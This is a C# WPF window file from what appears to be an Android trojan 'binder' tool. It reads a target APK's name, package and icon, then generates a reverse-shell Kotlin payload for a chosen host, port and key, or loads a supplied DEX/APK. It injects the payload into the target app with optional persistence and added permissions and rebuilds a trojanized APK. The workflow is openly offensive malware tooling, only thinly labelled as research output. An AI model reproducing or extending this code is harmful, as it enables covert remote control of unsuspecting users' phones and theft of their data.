using System;
using System.CodeDom.Compiler;
using System.ComponentModel;
using System.Diagnostics;
using System.IO;
using System.Windows;
using System.Windows.Controls;
using System.Windows.Markup;
using TcpServerApp.Services.Elite;
using Microsoft.Win32;

namespace TcpServerApp
{
    public partial class SmartBinderView : Window
    {
        public SmartBinderView()
        {
            InitializeComponent();
        }

        private async void BtnBrowseTarget_Click(object sender, RoutedEventArgs e)
        {
            var dialog = new Microsoft.Win32.OpenFileDialog { Filter = "APK Files (*.apk)|*.apk" };
            if (dialog.ShowDialog() == true)
            {
                txtTargetApk.Text = dialog.FileName;
                await ExtractAndDisplayApkInfo(dialog.FileName);
            }
        }

        private async System.Threading.Tasks.Task ExtractAndDisplayApkInfo(string apkPath)
        {
            try
            {
                pnlAppInfo.Visibility = Visibility.Collapsed;
                string aapt2 = TcpServerApp.Services.ToolLocator.Aapt2Path;
                if (!System.IO.File.Exists(aapt2))
                {
                    txtStatus.Text = "تحذير: aapt2 غير موجود";
                    return;
                }

                string result = await System.Threading.Tasks.Task.Run(() =>
                {
                    var psi = new System.Diagnostics.ProcessStartInfo
                    {
                        FileName = aapt2,
                        Arguments = $"dump badging \"{apkPath}\"",
                        RedirectStandardOutput = true,
                        RedirectStandardError  = true,
                        UseShellExecute = false,
                        CreateNoWindow  = true,
                        StandardOutputEncoding = System.Text.Encoding.UTF8
                    };
                    using var proc = System.Diagnostics.Process.Start(psi);
                    if (proc == null) return string.Empty;
                    string output = proc.StandardOutput.ReadToEnd(); // قراءة قبل WaitForExit
                    proc.WaitForExit();
                    return output;
                });

                if (string.IsNullOrEmpty(result)) return;


                string packageName = "Unknown";
                string versionName = "Unknown";
                string appName = "Unknown";
                string iconPath = "";

                var lines = result.Split('\n');
                foreach (var line in lines)
                {
                    if (line.StartsWith("package:", StringComparison.OrdinalIgnoreCase))
                    {
                        var nameMatch = System.Text.RegularExpressions.Regex.Match(line, @"name='([^']+)'");
                        if (nameMatch.Success) packageName = nameMatch.Groups[1].Value;

                        var verMatch = System.Text.RegularExpressions.Regex.Match(line, @"versionName='([^']+)'");
                        if (verMatch.Success) versionName = verMatch.Groups[1].Value;
                    }
                    else if (line.StartsWith("application-label:", StringComparison.OrdinalIgnoreCase) || line.StartsWith("application-label-en:", StringComparison.OrdinalIgnoreCase))
                    {
                        var match = System.Text.RegularExpressions.Regex.Match(line, @"'([^']+)'");
                        if (match.Success) appName = match.Groups[1].Value;
                    }
                    else if ((line.StartsWith("application-icon-", StringComparison.OrdinalIgnoreCase) || line.StartsWith("application: label=", StringComparison.OrdinalIgnoreCase)) && line.Contains("icon="))
                    {
                        var match = System.Text.RegularExpressions.Regex.Match(line, @"icon='([^']+)'");
                        if (match.Success) iconPath = match.Groups[1].Value;
                        else
                        {
                           var match2 = System.Text.RegularExpressions.Regex.Match(line, @"'([^']+)'");
                           if (match2.Success) iconPath = match2.Groups[1].Value;
                        }
                    }
                }

                if (appName == "Unknown")
                {
                    var appMatch = System.Text.RegularExpressions.Regex.Match(result, @"application: label='([^']+)'");
                    if (appMatch.Success) appName = appMatch.Groups[1].Value;
                }

                Dispatcher.Invoke(() =>
                {
                    txtDisplayAppName.Text = appName;
                    txtDisplayAppPackage.Text = packageName;
                    txtDisplayAppVersion.Text = $"Version: {versionName}";
                    pnlAppInfo.Visibility = Visibility.Visible;
                    
                    if (appName != "Unknown") txtAppName.Text = appName;
                    if (packageName != "Unknown") txtPackageName.Text = packageName;
                });

                if (!string.IsNullOrEmpty(iconPath))
                {
                    using (var zip = System.IO.Compression.ZipFile.OpenRead(apkPath))
                    {
                        var entry = zip.GetEntry(iconPath);
                        if (entry != null)
                        {
                            using (var stream = entry.Open())
                            using (var ms = new System.IO.MemoryStream())
                            {
                                await stream.CopyToAsync(ms);
                                ms.Position = 0;
                                Dispatcher.Invoke(() =>
                                {
                                    var bitmap = new System.Windows.Media.Imaging.BitmapImage();
                                    bitmap.BeginInit();
                                    bitmap.CacheOption = System.Windows.Media.Imaging.BitmapCacheOption.OnLoad;
                                    bitmap.StreamSource = ms;
                                    bitmap.EndInit();
                                    imgAppIcon.Source = bitmap;
                                });
                            }
                        }
                    }
                }
                else 
                {
                     Dispatcher.Invoke(() => { imgAppIcon.Source = null; });
                }
            }
            catch (Exception ex)
            {
                Dispatcher.Invoke(() => { txtStatus.Text = "Error reading APK info: " + ex.Message; });
            }
        }

        private void RbPayload_Checked(object sender, RoutedEventArgs e)
        {
            if (pnlSelectPayload == null) return;
            pnlSelectPayload.Visibility = (rbSelect.IsChecked == true) ? Visibility.Visible : Visibility.Collapsed;
            if (pnlGeneratePayload != null)
                pnlGeneratePayload.Visibility = (rbGenerate.IsChecked == true) ? Visibility.Visible : Visibility.Collapsed;
        }

        private void RbPerms_Checked(object sender, RoutedEventArgs e)
        {
            if (txtExtraPerms != null)
            {
                txtExtraPerms.Visibility = (rbSpecifyPerms.IsChecked == true) ? Visibility.Visible : Visibility.Collapsed;
            }
        }

        private void BtnBrowsePayload_Click(object sender, RoutedEventArgs e)
        {
            var dialog = new Microsoft.Win32.OpenFileDialog { Filter = "DEX Files (*.dex)|*.dex|APK Files (*.apk)|*.apk" };
            if (dialog.ShowDialog() == true)
            {
                txtPayloadPath.Text = dialog.FileName;
            }
        }

        private async void BtnBind_Click(object sender, RoutedEventArgs e)
        {
            string targetApk = txtTargetApk.Text;
            if (string.IsNullOrEmpty(targetApk))
            {
                System.Windows.MessageBox.Show("الرجاء اختيار التطبيق الهدف");
                return;
            }
            
            string outputDir = System.IO.Path.Combine(AppDomain.CurrentDomain.BaseDirectory, "ResearchOutput", "Binder");
            System.IO.Directory.CreateDirectory(outputDir);
            
            txtStatus.Text = "Initializing...";
            var service = new TcpServerApp.Services.Elite.ElitePayloadService();
            
            try 
            {
                string payloadPath;

                    // 1. Determine Payload Source
                if (rbGenerate.IsChecked == true)
                {
                    txtStatus.Text = "Generating fresh payload (Reverse Shell)...";
                    
                    // Generate temp payload
                    string tempBuildDir = System.IO.Path.Combine(outputDir, "TempPayload");
                    System.IO.Directory.CreateDirectory(tempBuildDir);
                    
                    string defaultHost = txtHost.Text;
                    string defaultPort = txtPort.Text;
					string defaultKey = txtKey.Text;
                    // Using the new centralized template engine
                    string kotlinCode = TcpServerApp.Services.Elite.PayloadTemplates.GenerateKotlinPayload(
                        defaultHost, 
                        defaultPort, 
                        false,
                        true, 
                        false,
                        true,
                        defaultKey
                    );
                    
                    payloadPath = await service.CompileKotlinPayloadAsync(tempBuildDir, kotlinCode);
                    txtStatus.Text = "Payload Generated.";
                }
                else
                {
                    payloadPath = txtPayloadPath.Text;
                    if (!System.IO.File.Exists(payloadPath))
                    {
                         System.Windows.MessageBox.Show("ملف الحمولة غير موجود");
                         return;
                    }
                }

                // 2. Bind
                txtStatus.Text = "Binding in progress (Decompile -> Inject -> Rebuild)...";
                
                bool enablePersistence = chkPersistence.IsChecked == true;
                if (enablePersistence) txtStatus.Text += " [Adding Persistence]";

                System.Collections.Generic.List<string> extraPerms = null;
                if (rbSpecifyPerms.IsChecked == true && !string.IsNullOrWhiteSpace(txtExtraPerms.Text))
                {
                    extraPerms = new System.Collections.Generic.List<string>();
                    var perms = txtExtraPerms.Text.Split(new[] { ',', '\n', ';' }, StringSplitOptions.RemoveEmptyEntries);
                    foreach (var p in perms)
                    {
                        string permName = p.Trim();
                        if (!permName.StartsWith("android.permission.") && !permName.Contains("."))
                            permName = "android.permission." + permName;
                        extraPerms.Add(permName);
                    }
                }

                string appName = txtAppName.Text;
                string packageName = txtPackageName.Text;
                
                int injectionMethod = 0;
                Dispatcher.Invoke(() => { injectionMethod = cmbInjectionMethod.SelectedIndex; });

                string finalApk = await service.BindPayloadAsync(targetApk, payloadPath, outputDir, enablePersistence, extraPerms, null, packageName, null, null, appName, injectionMethod);
                
                txtStatus.Text = "Success!";
                if (System.Windows.MessageBox.Show($"تم الدمج بنجاح!\nالمسار: {finalApk}\nهل تريد فتح المجلد؟", "نجاح", MessageBoxButton.YesNo, System.Windows.MessageBoxImage.Information) == MessageBoxResult.Yes)
                {
                    System.Diagnostics.Process.Start("explorer.exe", outputDir);
                }
            }
            catch (Exception ex)
            {
                txtStatus.Text = $"Error: {ex.Message}";
                System.Windows.MessageBox.Show($"فشلت العملية: {ex.Message}", "خطأ", MessageBoxButton.OK, System.Windows.MessageBoxImage.Error);
            }
        }
    }
}
